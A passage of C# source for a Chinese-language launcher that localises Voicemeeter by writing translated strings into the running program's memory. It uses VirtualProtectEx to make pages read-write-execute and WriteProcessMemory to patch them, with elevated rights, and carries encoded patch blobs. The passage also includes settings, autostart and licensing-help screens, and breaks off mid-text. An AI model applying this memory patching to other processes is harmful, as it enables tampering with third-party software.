                long pageStart = (long)addr & ~0xFFF;
                IntPtr pageEnd = (IntPtr)(((long)addr + data.Length + 0xFFF) & ~0xFFF);
                uint old;
                VirtualProtectEx(hProc, (IntPtr)pageStart, (IntPtr)((long)pageEnd - pageStart), PAGE_EXECUTE_READWRITE, out old);
                IntPtr written;
                if (WriteProcessMemory(hProc, addr, data, (IntPtr)data.Length, out written)) ok++;
            }
            LastOk = ok; LastTotal = total;
            return ok > total * 8 / 10;
        }

        internal static readonly System.Collections.Generic.Dictionary<string, TargetInfo> Targets =
            new System.Collections.Generic.Dictionary<string, TargetInfo>();

        internal static readonly string[] TargetOrder = {
            "potato_x64", "potato_x86", "banana_x64", "banana_x86", "vm_x64", "vm_x86"
        };

        internal static void InitTargets()
        {
            if (Targets.Count > 0) return;
            Targets["potato_x64"] = new TargetInfo("potato_x64", "voicemeeter8x64.exe",
                "Voicemeeter Potato（64 位）", POTATO_X64_COUNT, GZ_POTATO_X64);
            Targets["potato_x86"] = new TargetInfo("potato_x86", "voicemeeter8.exe",
                "Voicemeeter Potato（32 位）", POTATO_X86_COUNT, GZ_POTATO_X86);
            Targets["banana_x64"] = new TargetInfo("banana_x64", "voicemeeterpro_x64.exe",
                "Voicemeeter Banana（64 位）", BANANA_X64_COUNT, GZ_BANANA_X64);
            Targets["banana_x86"] = new TargetInfo("banana_x86", "voicemeeterpro.exe",
                "Voicemeeter Banana（32 位）", BANANA_X86_COUNT, GZ_BANANA_X86);
            Targets["vm_x64"] = new TargetInfo("vm_x64", "voicemeeter_x64.exe",
                "Voicemeeter（64 位）", VM_X64_COUNT, GZ_VM_X64);
            Targets["vm_x86"] = new TargetInfo("vm_x86", "voicemeeter.exe",
                "Voicemeeter（32 位）", VM_X86_COUNT, GZ_VM_X86);
        }

        internal static byte[] BlobOf(string key)
        {
            TargetInfo ti;
            if (key == null || !Targets.TryGetValue(key, out ti)) return null;
            try { return UnGz(ti.Blob); }
            catch { return null; }
        }

        static byte[] UnGz(string b64)
        {
            byte[] gz = Convert.FromBase64String(b64.Replace("\n", "").Replace("\r", ""));
            using (MemoryStream src = new MemoryStream(gz))
            using (GZipStream zs = new GZipStream(src, CompressionMode.Decompress))
            using (MemoryStream dst = new MemoryStream())
            {
                byte[] buf = new byte[8192];
                int n;
                while ((n = zs.Read(buf, 0, buf.Length)) > 0) dst.Write(buf, 0, n);
                return dst.ToArray();
            }
        }
    }

    class TargetInfo
    {
        internal string Key, FileName, Display;
        internal int Count;
        internal string Blob;

        internal TargetInfo(string key, string file, string display, int count, string blob)
        {
            Key = key; FileName = file; Display = display; Count = count; Blob = blob;
        }

        public override string ToString()
        {
            return Display + "   ·   " + FileName;
        }
    }

    static class AppSettings
    {
        internal static string Target = "potato_x64";
        internal static int SplashSeconds = 5;
        internal static bool AutoStart = false;

        const string RunValueName = "VoicemeeterZHLauncher";
        const string RunKeyPath = @"Software\Microsoft\Windows\CurrentVersion\Run";

        internal static string DirPath()
        {
            return Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                "VoicemeeterZH");
        }

        internal static string FilePath()
        {
            return Path.Combine(DirPath(), "settings.ini");
        }

        internal static void Load()
        {
            Target = "potato_x64"; SplashSeconds = 5; AutoStart = false;
            try
            {
                string f = FilePath();
                if (File.Exists(f))
                {
                    foreach (string line in File.ReadAllLines(f, Encoding.UTF8))
                    {
                        int p = line.IndexOf('=');
                        if (p <= 0) continue;
                        string k = line.Substring(0, p).Trim();
                        string v = line.Substring(p + 1).Trim();
                        if (k.Equals("Target", StringComparison.OrdinalIgnoreCase) && v.Length > 0) Target = v;
                        else if (k.Equals("SplashSeconds", StringComparison.OrdinalIgnoreCase))
                        {
                            int n;
                            if (int.TryParse(v, out n)) SplashSeconds = n;
                        }
                        else if (k.Equals("AutoStart", StringComparison.OrdinalIgnoreCase)) AutoStart = (v == "1");
                    }
                }
            }
            catch { }
            if (SplashSeconds < 0) SplashSeconds = 0;
            if (SplashSeconds > 15) SplashSeconds = 15;
            if (Program.Targets.Count > 0 && !Program.Targets.ContainsKey(Target)) Target = "potato_x64";
        }

        internal static void Save()
        {
            try
            {
                string d = DirPath();
                if (!Directory.Exists(d)) Directory.CreateDirectory(d);
                StringBuilder sb = new StringBuilder();
                sb.AppendLine("# Voicemeeter 中文界面启动器 设置文件");
                sb.AppendLine("Target=" + Target);
                sb.AppendLine("SplashSeconds=" + SplashSeconds);
                sb.AppendLine("AutoStart=" + (AutoStart ? "1" : "0"));
                File.WriteAllText(FilePath(), sb.ToString(), Encoding.UTF8);
            }
            catch { }
        }

        internal static void SyncAutoStart()
        {
            try
            {
                using (RegistryKey rk = Registry.CurrentUser.OpenSubKey(RunKeyPath, true))
                {
                    if (rk == null) return;
                    if (AutoStart)
                        rk.SetValue(RunValueName, "\"" + Application.ExecutablePath + "\" --autostart");
                    else if (rk.GetValue(RunValueName) != null)
                        rk.DeleteValue(RunValueName, false);
                }
            }
            catch { }
        }

        internal static string KeyOfFile(string path)
        {
            if (path == null || path.Length == 0) return null;
            string n;
            try { n = Path.GetFileName(path).ToLowerInvariant(); }
            catch { return null; }
            foreach (System.Collections.Generic.KeyValuePair<string, TargetInfo> kv in Program.Targets)
                if (kv.Value.FileName.ToLowerInvariant() == n) return kv.Key;
            return null;
        }
    }

    static class ConfigInfo
    {
        static string ConfigFile()
        {
            string name = "VoiceMeeterPotatoDefault.xml";
            string t = AppSettings.Target;
            if (t != null)
            {
                if (t.StartsWith("banana")) name = "VoiceMeeterBananaDefault.xml";
                else if (t.StartsWith("vm_")) name = "VoiceMeeterDefault.xml";
            }
            return Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), name);
        }

        internal static void OpenConfigDir()
        {
            try
            {
                string f = ConfigFile();
                string dir = Path.GetDirectoryName(f);
                if (File.Exists(f))
                {
                    Process.Start("explorer.exe", "/select,\"" + f + "\"");
                }
                else if (Directory.Exists(dir))
                {
                    Process.Start("explorer.exe", "\"" + dir + "\"");
                    MessageBox.Show("未找到配置文件：\n" + f +
                        "\n\n已打开所在目录。首次启动 Voicemeeter 后会在此生成默认配置文件。",
                        "打开配置目录", MessageBoxButtons.OK, MessageBoxIcon.Information);
                }
                else
                {
                    MessageBox.Show("未找到配置目录：\n" + dir,
                        "打开配置目录", MessageBoxButtons.OK, MessageBoxIcon.Warning);
                }
            }
            catch (Exception ex)
            {
                MessageBox.Show("打开配置目录失败：" + ex.Message,
                    "打开配置目录", MessageBoxButtons.OK, MessageBoxIcon.Warning);
            }
        }
    }

    class SplashForm : Form
    {
        const int W = 600, H = 556;
        internal const string PATCH_VER = "V1.4";
        internal const string PATCH_TARGET = "Voicemeeter 3.1.3.4";
        static int DURATION = 5000;
        static TargetInfo Target = null;
        readonly Timer ticker = new Timer();
        int elapsed = 0;
        public bool LicenseRequested = false;

        Rectangle SBtnRect
        {
            get
            {
                int py = H - 84;
                return new Rectangle(40, py - 48, 92, 32);
            }
        }

        Rectangle CBtnRect
        {
            get
            {
                int py = H - 84;
                return new Rectangle(140, py - 48, 150, 32);
            }
        }

        Rectangle LBtnRect
        {
            get
            {
                int py = H - 84;
                return new Rectangle(298, py - 48, 262, 32);
            }
        }

        static readonly Color BgTL = Color.FromArgb(13, 19, 28);
        static readonly Color BgBR = Color.FromArgb(28, 42, 60);
        static readonly Color Accent = Color.FromArgb(47, 129, 247);
        static readonly Color Accent2 = Color.FromArgb(56, 217, 192);
        static readonly Color FgMain = Color.FromArgb(232, 239, 247);
        static readonly Color FgSub = Color.FromArgb(142, 166, 190);
        static readonly Color Gold = Color.FromArgb(255, 185, 90);
        static readonly Color CopyC = Color.FromArgb(96, 140, 165, 190);

        Font fTitle, fSub, fBody, fKey, fBullet, fSmall, fIcon, fCopy;

        public static bool ShowSplash(int ms, TargetInfo target)
        {
            try
            {
                Target = target;
                DURATION = ms < 400 ? 400 : ms;
                using (SplashForm sp = new SplashForm())
                {
                    sp.ShowDialog();
                    return sp.LicenseRequested;
                }
            }
            catch { }
            return false;
        }

        public SplashForm()
        {
            FormBorderStyle = FormBorderStyle.None;
            StartPosition = FormStartPosition.CenterScreen;
            ClientSize = new Size(W, H);
            ShowInTaskbar = false;
            TopMost = true;
            BackColor = BgTL;
            AutoScaleMode = AutoScaleMode.None;
            SetStyle(ControlStyles.AllPaintingInWmPaint | ControlStyles.UserPaint | ControlStyles.OptimizedDoubleBuffer, true);
            DoubleBuffered = true;
            try { Region = new Region(Round(new Rectangle(0, 0, W, H), 16)); } catch { }

            fTitle = MkFont(21f, FontStyle.Bold);
            fSub = MkFont(9.5f, FontStyle.Regular);
            fBody = MkFont(12f, FontStyle.Regular);
            fKey = MkFont(10f, FontStyle.Regular);
            fBullet = MkFont(9.5f, FontStyle.Regular);
            fSmall = MkFont(9f, FontStyle.Regular);
            fIcon = MkFont(15f, FontStyle.Bold);
            fCopy = MkFont(8.5f, FontStyle.Regular);

            ticker.Interval = 40;
            ticker.Tick += Ticker_Tick;
            ticker.Start();
        }

        static Font MkFont(float sz, FontStyle st)
        {
            try { return new Font("Microsoft YaHei UI", sz, st); }
            catch
            {
                try { return new Font("微软雅黑", sz, st); }
                catch { return new Font(FontFamily.GenericSansSerif, sz, st); }
            }
        }

        void Ticker_Tick(object sender, EventArgs e)
        {
            elapsed += ticker.Interval;
            if (elapsed >= DURATION - 400)
            {
                double k = (double)(elapsed - (DURATION - 400)) / 400.0;
                if (k > 1) k = 1;
                if (k < 0) k = 0;
                try { Opacity = 1.0 - k; } catch { }
            }
            if (elapsed >= DURATION)
            {
                ticker.Stop();
                Close();
                return;
            }
            Invalidate();
        }

        protected override void OnMouseClick(MouseEventArgs e)
        {
            base.OnMouseClick(e);
            if (SBtnRect.Contains(e.Location))
            {
                SettingsForm.ShowSettings();
                int sec = AppSettings.SplashSeconds;
                if (sec <= 0) { ticker.Stop(); Close(); return; }
                DURATION = sec * 1000;
                elapsed = 0;
                try { Opacity = 1.0; } catch { }
                if (!ticker.Enabled) ticker.Start();
                Invalidate();
                return;
            }
            if (CBtnRect.Contains(e.Location)) { ConfigInfo.OpenConfigDir(); return; }
            if (LBtnRect.Contains(e.Location)) LicenseRequested = true;
            ticker.Stop();
            Close();
        }

        static GraphicsPath Round(Rectangle r, int rad)
        {
            GraphicsPath gp = new GraphicsPath();
            int d = rad * 2;
            if (d > r.Width) d = r.Width;
            if (d > r.Height) d = r.Height;
            if (d <= 0) { gp.AddRectangle(r); return gp; }
            gp.AddArc(r.X, r.Y, d, d, 180, 90);
            gp.AddArc(r.Right - d, r.Y, d, d, 270, 90);
            gp.AddArc(r.Right - d, r.Bottom - d, d, d, 0, 90);
            gp.AddArc(r.X, r.Bottom - d, d, d, 90, 90);
            gp.CloseFigure();
            return gp;
        }

        void DrawInfo(Graphics g, string key, string val, float y, Color vc)
        {
            using (SolidBrush kb = new SolidBrush(FgSub)) g.DrawString(key, fKey, kb, 40f, y + 2f);
            using (SolidBrush vb = new SolidBrush(vc)) g.DrawString(val, fBody, vb, 138f, y);
        }

        void DrawBullet(Graphics g, string text, float y)
        {
            using (SolidBrush dot = new SolidBrush(Accent2))
                g.FillEllipse(dot, 42f, y + 7f, 5f, 5f);
            using (SolidBrush tb = new SolidBrush(FgMain))
                g.DrawString(text, fBullet, tb, 58f, y);
        }

        protected override void OnPaint(PaintEventArgs e)
        {
            Graphics g = e.Graphics;
            g.SmoothingMode = SmoothingMode.AntiAlias;
            g.TextRenderingHint = System.Drawing.Text.TextRenderingHint.AntiAlias;

            Rectangle full = new Rectangle(0, 0, W, H);
            using (LinearGradientBrush br = new LinearGradientBrush(full, BgTL, BgBR, 45f))
                g.FillRectangle(br, full);

            using (GraphicsPath gp = new GraphicsPath())
            {
                gp.AddEllipse(W - 300, -200, 470, 470);
                using (PathGradientBrush pgb = new PathGradientBrush(gp))
                {
                    pgb.CenterColor = Color.FromArgb(95, Accent);
                    pgb.SurroundColors = new Color[] { Color.FromArgb(0, Accent) };
                    g.FillPath(pgb, gp);
                }
            }
            using (GraphicsPath gp = new GraphicsPath())
            {
                gp.AddEllipse(-180, H - 180, 400, 400);
                using (PathGradientBrush pgb = new PathGradientBrush(gp))
                {
                    pgb.CenterColor = Color.FromArgb(60, Accent2);
                    pgb.SurroundColors = new Color[] { Color.FromArgb(0, Accent2) };
                    g.FillPath(pgb, gp);
                }
            }

            using (Pen pen = new Pen(Color.FromArgb(120, Accent2), 2f))
                g.DrawLine(pen, 8, 1.5f, W - 8, 1.5f);

            Rectangle ico = new Rectangle(40, 40, 56, 56);
            using (GraphicsPath gp = Round(ico, 16))
            {
                using (LinearGradientBrush br = new LinearGradientBrush(ico, Accent, Accent2, 45f))
                    g.FillPath(br, gp);
                using (StringFormat sf = new StringFormat())
                {
                    sf.Alignment = StringAlignment.Center;
                    sf.LineAlignment = StringAlignment.Center;
                    g.DrawString("VM", fIcon, Brushes.White, ico, sf);
                }
            }

            using (SolidBrush b = new SolidBrush(FgMain)) g.DrawString("Voicemeeter Potato", fTitle, b, 114f, 40f);
            using (SolidBrush b = new SolidBrush(FgSub)) g.DrawString("中文界面启动器  ·  V1.4  免安装分享版", fSub, b, 116f, 78f);

            using (Pen pen = new Pen(Color.FromArgb(55, 255, 255, 255)))
                g.DrawLine(pen, 40, 118, W - 40, 118);

            float y = 136f;
            DrawInfo(g, "制作", "杨爽工作室", y, Gold); y += 34f;
            DrawInfo(g, "提醒", "告诉杨爽该更新", y, Gold); y += 34f;
            DrawInfo(g, "适用版本", Target == null ? "Voicemeeter" : Target.Display, y, FgMain); y += 34f;
            DrawInfo(g, "汉化补丁", "VMCN " + PATCH_VER + "  ·  适配 " + PATCH_TARGET, y, Gold); y += 42f;

            using (SolidBrush b = new SolidBrush(Accent2)) g.DrawString("它能做什么", fKey, b, 40f, y); y += 26f;
            DrawBullet(g, (Target == null ? 0 : Target.Count) + " 条界面文本汉化：菜单、设置面板、对话框与悬停提示", y); y += 24f;
            DrawBullet(g, "运行时在内存中替换，不改动原程序文件，关闭即恢复原版", y); y += 24f;
            DrawBullet(g, "支持 Potato / Banana / Voicemeeter 三个系列，可在「设置」中切换", y); y += 30f;

            using (SolidBrush b = new SolidBrush(FgSub))
                g.DrawString("启动需管理员权限（UAC 提权），请在提示框点击「是」", fSmall, b, 40f, y);
            Rectangle lb = LBtnRect;
            using (GraphicsPath gp = Round(lb, 9))
            {
                using (SolidBrush b = new SolidBrush(Color.FromArgb(40, Accent))) g.FillPath(b, gp);
                using (Pen p = new Pen(Color.FromArgb(150, Accent2), 1.2f)) g.DrawPath(p, gp);
            }
            using (StringFormat sf = new StringFormat())
            {
                sf.Alignment = StringAlignment.Center;
                sf.LineAlignment = StringAlignment.Center;
                using (SolidBrush b = new SolidBrush(FgMain))
                    g.DrawString("授权与激活帮助（挑战码 / REGEN）", fBullet, b, lb, sf);
            }

            Rectangle cb = CBtnRect;
            using (GraphicsPath gp = Round(cb, 9))
            {
                using (SolidBrush b = new SolidBrush(Color.FromArgb(26, Accent2))) g.FillPath(b, gp);
                using (Pen p = new Pen(Color.FromArgb(120, Accent2), 1.2f)) g.DrawPath(p, gp);
            }
            using (StringFormat sf2 = new StringFormat())
            {
                sf2.Alignment = StringAlignment.Center;
                sf2.LineAlignment = StringAlignment.Center;
                using (SolidBrush b = new SolidBrush(FgMain))
                    g.DrawString("打开配置目录", fBullet, b, cb, sf2);
            }

            Rectangle sb = SBtnRect;
            using (GraphicsPath gp = Round(sb, 9))
            {
                using (SolidBrush b = new SolidBrush(Color.FromArgb(30, Accent))) g.FillPath(b, gp);
                using (Pen p = new Pen(Color.FromArgb(130, Accent), 1.2f)) g.DrawPath(p, gp);
            }
            using (StringFormat sf3 = new StringFormat())
            {
                sf3.Alignment = StringAlignment.Center;
                sf3.LineAlignment = StringAlignment.Center;
                using (SolidBrush b = new SolidBrush(FgMain))
                    g.DrawString("设置", fBullet, b, sb, sf3);
            }


            int py = H - 84;
            Rectangle track = new Rectangle(40, py, W - 80, 6);
            using (GraphicsPath gp = Round(track, 3))
            using (SolidBrush b = new SolidBrush(Color.FromArgb(48, 255, 255, 255)))
                g.FillPath(b, gp);

            double ratio = (double)elapsed / DURATION;
            if (ratio > 1) ratio = 1;
            int pw = (int)((W - 80) * ratio);
            if (pw > 3)
            {
                Rectangle bar = new Rectangle(40, py, pw, 6);
                Rectangle glow = new Rectangle(40, py, Math.Max(pw, 12), 6);
                using (GraphicsPath gp = Round(bar, 3))
                using (LinearGradientBrush br = new LinearGradientBrush(glow, Accent, Accent2, 0f))
                    g.FillPath(br, gp);
            }

            using (SolidBrush b = new SolidBrush(FgSub))
            {
                g.DrawString("正在准备中文界面…", fSmall, b, 40f, py + 14f);
                string right = ((DURATION + 999) / 1000) + " 秒后自动开始（点击画面可跳过）";
                SizeF rs = g.MeasureString(right, fSmall);
                g.DrawString(right, fSmall, b, W - 40 - rs.Width, py + 14f);
            }

            using (SolidBrush b = new SolidBrush(CopyC))
            {
                string copy = "© 杨爽工作室   ·   Powered by Marvis   ·   免费分享，请勿商用";
                SizeF cs = g.MeasureString(copy, fCopy);
                g.DrawString(copy, fCopy, b, (W - cs.Width) / 2f, H - 30f);
            }
        }

        protected override void Dispose(bool disposing)
        {
            if (disposing)
            {
                try { ticker.Stop(); ticker.Dispose(); } catch { }
                foreach (Font f in new Font[] { fTitle, fSub, fBody, fKey, fBullet, fSmall, fIcon, fCopy })
                    try { if (f != null) f.Dispose(); } catch { }
            }
            base.Dispose(disposing);
        }
    }


    class SettingsForm : Form
    {
        static readonly Color SBg = Color.FromArgb(18, 24, 34);
        static readonly Color SEdit = Color.FromArgb(36, 48, 64);
        static readonly Color SFg = Color.FromArgb(232, 239, 247);
        static readonly Color SDim = Color.FromArgb(142, 166, 190);
        static readonly Color SAcc = Color.FromArgb(47, 129, 247);
        static readonly Color SAcc2 = Color.FromArgb(56, 217, 192);
        static readonly Color Gold = Color.FromArgb(255, 185, 90);

        ComboBox cbTarget;
        NumericUpDown nuSec;
        CheckBox ckAuto;
        Label lbState, lbCount;
        internal bool dirty = false;

        public static void ShowSettings()
        {
            try
            {
                using (SettingsForm f = new SettingsForm())
                {
                    f.ShowDialog();
                    if (f.dirty) AppSettings.Load();
                }
            }
            catch { }
        }

        static Font SF(float sz, FontStyle st)
        {
            try { return new Font("Microsoft YaHei UI", sz, st); }
            catch
            {
                try { return new Font("微软雅黑", sz, st); }
                catch { return new Font(FontFamily.GenericSansSerif, sz, st); }
            }
        }

        Label MkLabel(string text, int x, int y, float sz, Color c, bool bold)
        {
            Label l = new Label();
            l.Text = text;
            l.AutoSize = true;
            l.Left = x;
            l.Top = y;
            l.ForeColor = c;
            l.BackColor = SBg;
            l.Font = SF(sz, bold ? FontStyle.Bold : FontStyle.Regular);
            return l;
        }

        Button MkBtn(string text, int x, int y, int w, bool primary)
        {
            Button b = new Button();
            b.Text = text;
            b.FlatStyle = FlatStyle.Flat;
            b.FlatAppearance.BorderSize = 1;
            b.FlatAppearance.BorderColor = primary ? SAcc : Color.FromArgb(58, 86, 116);
            b.BackColor = primary ? Color.FromArgb(40, SAcc) : SEdit;
            b.ForeColor = SFg;
            b.Font = SF(9.5f, FontStyle.Regular);
            b.Cursor = Cursors.Hand;
            b.SetBounds(x, y, w, 32);
            return b;
        }

        public SettingsForm()
        {
            Text = "设置 - Voicemeeter 中文界面启动器";
            ClientSize = new Size(620, 476);
            FormBorderStyle = FormBorderStyle.FixedSingle;
            MaximizeBox = false;
            MinimizeBox = false;
            StartPosition = FormStartPosition.CenterScreen;
            BackColor = SBg;
            ForeColor = SFg;
            Font = SF(10f, FontStyle.Regular);
            AutoScaleMode = AutoScaleMode.None;

            Controls.Add(MkLabel("启动器设置", 22, 16, 15f, SFg, true));
            Controls.Add(MkLabel("设置保存在本机，下次启动自动生效", 24, 48, 9f, SDim, false));

            Controls.Add(MkLabel("① 汉化目标程序", 24, 82, 10f, SAcc2, true));

            cbTarget = new ComboBox();
            cbTarget.DropDownStyle = ComboBoxStyle.DropDownList;
            cbTarget.FlatStyle = FlatStyle.Flat;
            cbTarget.BackColor = SEdit;
            cbTarget.ForeColor = SFg;
            cbTarget.Font = SF(9.5f, FontStyle.Regular);
            cbTarget.SetBounds(24, 108, 572, 26);
            foreach (string k in Program.TargetOrder)
            {
                TargetInfo ti;
                if (!Program.Targets.TryGetValue(k, out ti)) continue;
                cbTarget.Items.Add(ti);
                if (ti.Key == AppSettings.Target) cbTarget.SelectedItem = ti;
            }
            if (cbTarget.SelectedIndex < 0 && cbTarget.Items.Count > 0) cbTarget.SelectedIndex = 0;
            cbTarget.SelectedIndexChanged += delegate { RefreshState(); };
            Controls.Add(cbTarget);

            lbState = MkLabel("", 24, 140, 9f, SDim, false);
            Controls.Add(lbState);

            lbCount = MkLabel("", 24, 162, 9f, SDim, false);
            Controls.Add(lbCount);

            Controls.Add(MkLabel("② 启动画面等待秒数", 24, 200, 10f, SAcc2, true));

            nuSec = new NumericUpDown();
            nuSec.Minimum = 0;
            nuSec.Maximum = 15;
            int v0 = AppSettings.SplashSeconds;
            if (v0 < 0) v0 = 0;
            if (v0 > 15) v0 = 15;
            nuSec.Value = v0;
            nuSec.BackColor = SEdit;
            nuSec.ForeColor = SFg;
            nuSec.BorderStyle = BorderStyle.FixedSingle;
            nuSec.Font = SF(10f, FontStyle.Regular);
            nuSec.SetBounds(24, 226, 78, 26);
            Controls.Add(nuSec);
            Controls.Add(MkLabel("秒（0 = 不显示启动画面，直接以中文界面拉起）", 112, 231, 9f, SDim, false));

            Controls.Add(MkLabel("③ 开机自动启动", 24, 270, 10f, SAcc2, true));

            ckAuto = new CheckBox();
            ckAuto.Text = "随 Windows 启动时自动以中文界面拉起 Voicemeeter（开机自启不显示启动画面）";
            ckAuto.Checked = AppSettings.AutoStart;
            ckAuto.ForeColor = SFg;
            ckAuto.BackColor = SBg;
            ckAuto.Font = SF(9f, FontStyle.Regular);
            ckAuto.AutoSize = true;
            ckAuto.Left = 24;
            ckAuto.Top = 296;
            Controls.Add(ckAuto);

            Controls.Add(MkLabel("开机自启写入当前用户 Run 注册表项，无需管理员权限；",
                24, 330, 8.5f, SDim, false));
            Controls.Add(MkLabel("启动器本身仍需 UAC 提权，才能把汉化补丁写入 Voicemeeter 进程内存。",
                24, 348, 8.5f, SDim, false));

            Button bDir = MkBtn("打开设置文件目录", 24, 420, 152, false);
            bDir.Click += delegate { OpenSettingsDir(); };
            Controls.Add(bDir);

            Button bSave = MkBtn("保存并应用", 380, 420, 104, true);
            bSave.Click += delegate { SaveAll(); };
            Controls.Add(bSave);

            Button bCancel = MkBtn("取消", 496, 420, 100, false);
            bCancel.Click += delegate { Close(); };
            Controls.Add(bCancel);

            RefreshState();
        }

        void RefreshState()
        {
            TargetInfo ti = cbTarget.SelectedItem as TargetInfo;
            if (ti == null) { lbState.Text = ""; lbCount.Text = ""; return; }
            string p = Program.FindTarget(ti.Key);
            if (p != null)
            {
                lbState.Text = "状态：已在本机检测到，启动时将直接使用";
                lbState.ForeColor = SAcc2;
            }
            else
            {
                lbState.Text = "状态：默认目录未检测到该版本（安装后会自动识别）";
                lbState.ForeColor = Gold;
            }
            lbCount.Text = "内置汉化条目：" + ti.Count + " 条（运行时内存替换，不改动原程序文件）";
        }

        void SaveAll()
        {
            TargetInfo ti = cbTarget.SelectedItem as TargetInfo;
            if (ti == null) return;

            if (Program.FindTarget(ti.Key) == null)
            {
                DialogResult r = MessageBox.Show(
                    "本机默认目录未检测到 " + ti.FileName + "。\n\n仍要保存该目标吗？\n" +
                    "（安装对应版本后，启动器会按默认路径自动识别）",
                    "设置", MessageBoxButtons.YesNo, MessageBoxIcon.Warning);
                if (r != DialogResult.Yes) return;
            }

            int sec = (int)nuSec.Value;
            AppSettings.Target = ti.Key;
            AppSettings.SplashSeconds = sec;
            AppSettings.AutoStart = ckAuto.Checked;
            AppSettings.Save();
            AppSettings.SyncAutoStart();
            dirty = true;

            MessageBox.Show("设置已保存。\n\n目标程序：" + ti.Display +
                "\n启动等待：" + (sec == 0 ? "不显示启动画面" : (sec + " 秒")) +
                "\n开机自启：" + (ckAuto.Checked ? "已开启" : "已关闭"),
                "设置", MessageBoxButtons.OK, MessageBoxIcon.Information);
            Close();
        }

        void OpenSettingsDir()
        {
            try
            {
                string d = AppSettings.DirPath();
                if (!Directory.Exists(d)) Directory.CreateDirectory(d);
                Process.Start("explorer.exe", "\"" + d + "\"");
            }
            catch (Exception ex)
            {
                MessageBox.Show("打开目录失败：" + ex.Message, "设置",
                    MessageBoxButtons.OK, MessageBoxIcon.Warning);
            }
        }
    }


    class LicenseForm : Form
    {
        const string T1 = @"Voicemeeter Potato 采用「单设备绑定」的挑战码 / 响应码（Challenge / Response）授权模式，
属于捐赠式软件（Donationware）：先免费试用，长期使用需购买授权。

【挑战码 Challenge】
由软件基于电脑的 CPU、主板等核心硬件信息生成，同时受系统环境与软件版本影响。
每台设备的挑战码具有唯一性，可理解为这台电脑的「指纹编号」。

【响应码 Response】
与挑战码一一对应，只在生成它的那台设备上有效。
激活后无需联网，即可使用授权覆盖的全部功能。

【授权价格分档】
个人 / 非盈利 / 教育场景：可在 P1-P5 档位中自选。
商业 / 专业场景：需在 P3-P5 档位中选择。
采购超过 100 份：可联系官方获取定制报价。

【系统兼容】
Windows XP 至 Windows 11，覆盖 32 位 / 64 位 / ARM64 架构。

【与本启动器的关系】
本工具只做界面文本汉化，不修改、不绕过任何授权逻辑，也不能代替授权使用。
购买与激活请一律通过 VB-Audio 官方渠道。";
        const string T2 = @"以下情况都可能导致挑战码变化，进而使原有响应码失效（激活失效）。

一、硬件相关变动
1. 更换 CPU 或主板 —— 最主要的触发原因，挑战码本身由它们生成。
2. BIOS 更新 —— 若更新改动了主板厂商、产品名称、BIOS 厂商等底层信息会触发；
   只做常规安全修补一般不影响，但存在风险。
3. 内存扩容 —— 极少数案例会触发（官方说明内存通常不影响挑战码）。

二、系统与设置变动
1. 重装 Windows 系统（即使同一台机器、同一块硬盘）。
2. 特定 Windows 更新（如 KB5063060 补丁、大版本系统迭代）。
3. 修改计算机名称、系统用户名。
4. 更新硬件驱动（如显卡驱动更新，已有实际触发案例）。

三、软件版本升级
1. 升级到 3.1.1.3：挑战码前缀变更为「G」。
2. 升级到 3.1.2.2：挑战码前缀变更为「H」。
3. 3.0.1.4 之前的旧版本：32 位与 64 位程序切换、Win10 常规更新、
   切换系统用户，都可能造成挑战码变动。

【预防建议】
每次准备重装系统、更换硬件、大幅更新驱动或升级 Voicemeeter 之前，
先备份一次硬件足迹文件（见「变更后怎么办」页），成本几乎为零。";
        const string T3 = @"方案一：恢复硬件足迹（Footprint）—— 硬件未变更时优先

硬件足迹是设备的硬件特征文件。在 CPU 与主板均未更换的前提下，
恢复足迹可以找回原挑战码，直接复用原有响应码，不消耗任何 REGEN 次数。

备份步骤（必须在授权已激活状态下操作）
1. 打开 Voicemeeter，进入授权激活窗口。
2. 在挑战码输入框上点击鼠标右键。
3. 选择导出足迹，得到文件 VB-Audio_PCFootprint.dat。
4. 保存到 U 盘、网盘等外部存储，不要只留在系统盘。

恢复步骤
1. 打开 Voicemeeter 授权窗口，先填入当初授权绑定的邮箱地址。
2. 在挑战码输入框上点击右键，导入之前备份的 VB-Audio_PCFootprint.dat。
3. 填入原响应码，完成激活。

注意：CPU 或主板已经更换时，足迹文件无法恢复生效，只能走方案二。

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

方案二：使用 REGEN 重新生成响应码

操作路径
1. 登录 VB-Audio 官方商店账户。
2. 进入 My License 页面。
3. 找到对应授权，点击 REGEN 按钮。
4. 填入当前的新挑战码，生成新的响应码。
5. 回到软件填入新响应码，完成激活。

注意：REGEN 会消耗授权的 REGEN 次数，次数为 0 时需付费购买。";
        const string T4 = @"一、基础与免费赠送权益

1. 每份初始授权自带基础 REGEN 次数。
   可用于挑战码变更后重新生成响应码，也可用于激活第二台设备。

2. 官方大版本迭代时会向所有终端用户免费赠送 REGEN：
   · 2024 年 6 月（3.1.1.3 版本更新）免费发放 1 次
   · 2025 年 11-12 月（3.1.2.2 版本更新）免费发放 1 次

二、付费购买规则（2026 年 6 月起生效）

1. 当该授权的 REGEN 次数为 0 时，My License 页面会出现 BUY REGEN 按钮。
2. 单次购买价格 = 该授权最低档位价格的一半。
3. 同一授权每 90 天仅可购买一次。

【成本提醒】
频繁重装系统、频繁更新驱动，等于在持续消耗 REGEN 次数与购买成本。
硬件没变时优先用足迹备份恢复，能直接省下这笔支出。";
        const string T5 = @"1. 出现原因不明的挑战码异常变更时，提取激活日志：
   我的文档 \ Voicemeeter \ Voicemeeter_ActivationLog.dat
   把该文件提交给官方排查，日志里有激活与挑战码变更记录。

2. 重装系统前建议一并备份该日志文件；
   重装系统后放回原目录，便于官方定位问题原因。

3. 授权 / 激活类问题，官方仅通过商店的联系表单处理；
   官方论坛渠道不解决授权问题，发帖基本无回应。

4. 官方客服仅支持英文沟通，不提供中文服务。
   提交时建议写清：设备型号、系统版本、授权邮箱、旧挑战码与新挑战码。

【本启动器能做什么 / 不能做什么】
可以做：查看挑战码变更原因、足迹备份恢复步骤、REGEN 规则、日志目录直达。
不能做：代为申请授权、赠送或修改 REGEN 次数、绕过任何授权校验。";
        const string T6 = @"历史沟通记录核心结论（供参考）

· 2021 年 —— 因设备故障导致挑战码变更，申请额外激活次数，
  官方提供了 2 次额外 REGEN，并明确说明后续无法继续免费赠送，需重新购买授权；
  同时建议硬件不变时通过备份足迹避免重复购买。

· 2022 年 —— 更新显卡驱动后挑战码变更，因硬件层面确实发生了相关变动，
  足迹无法恢复生效，最终需重新购买授权。

· 2023 年 —— 未更换硬件但激活失效，
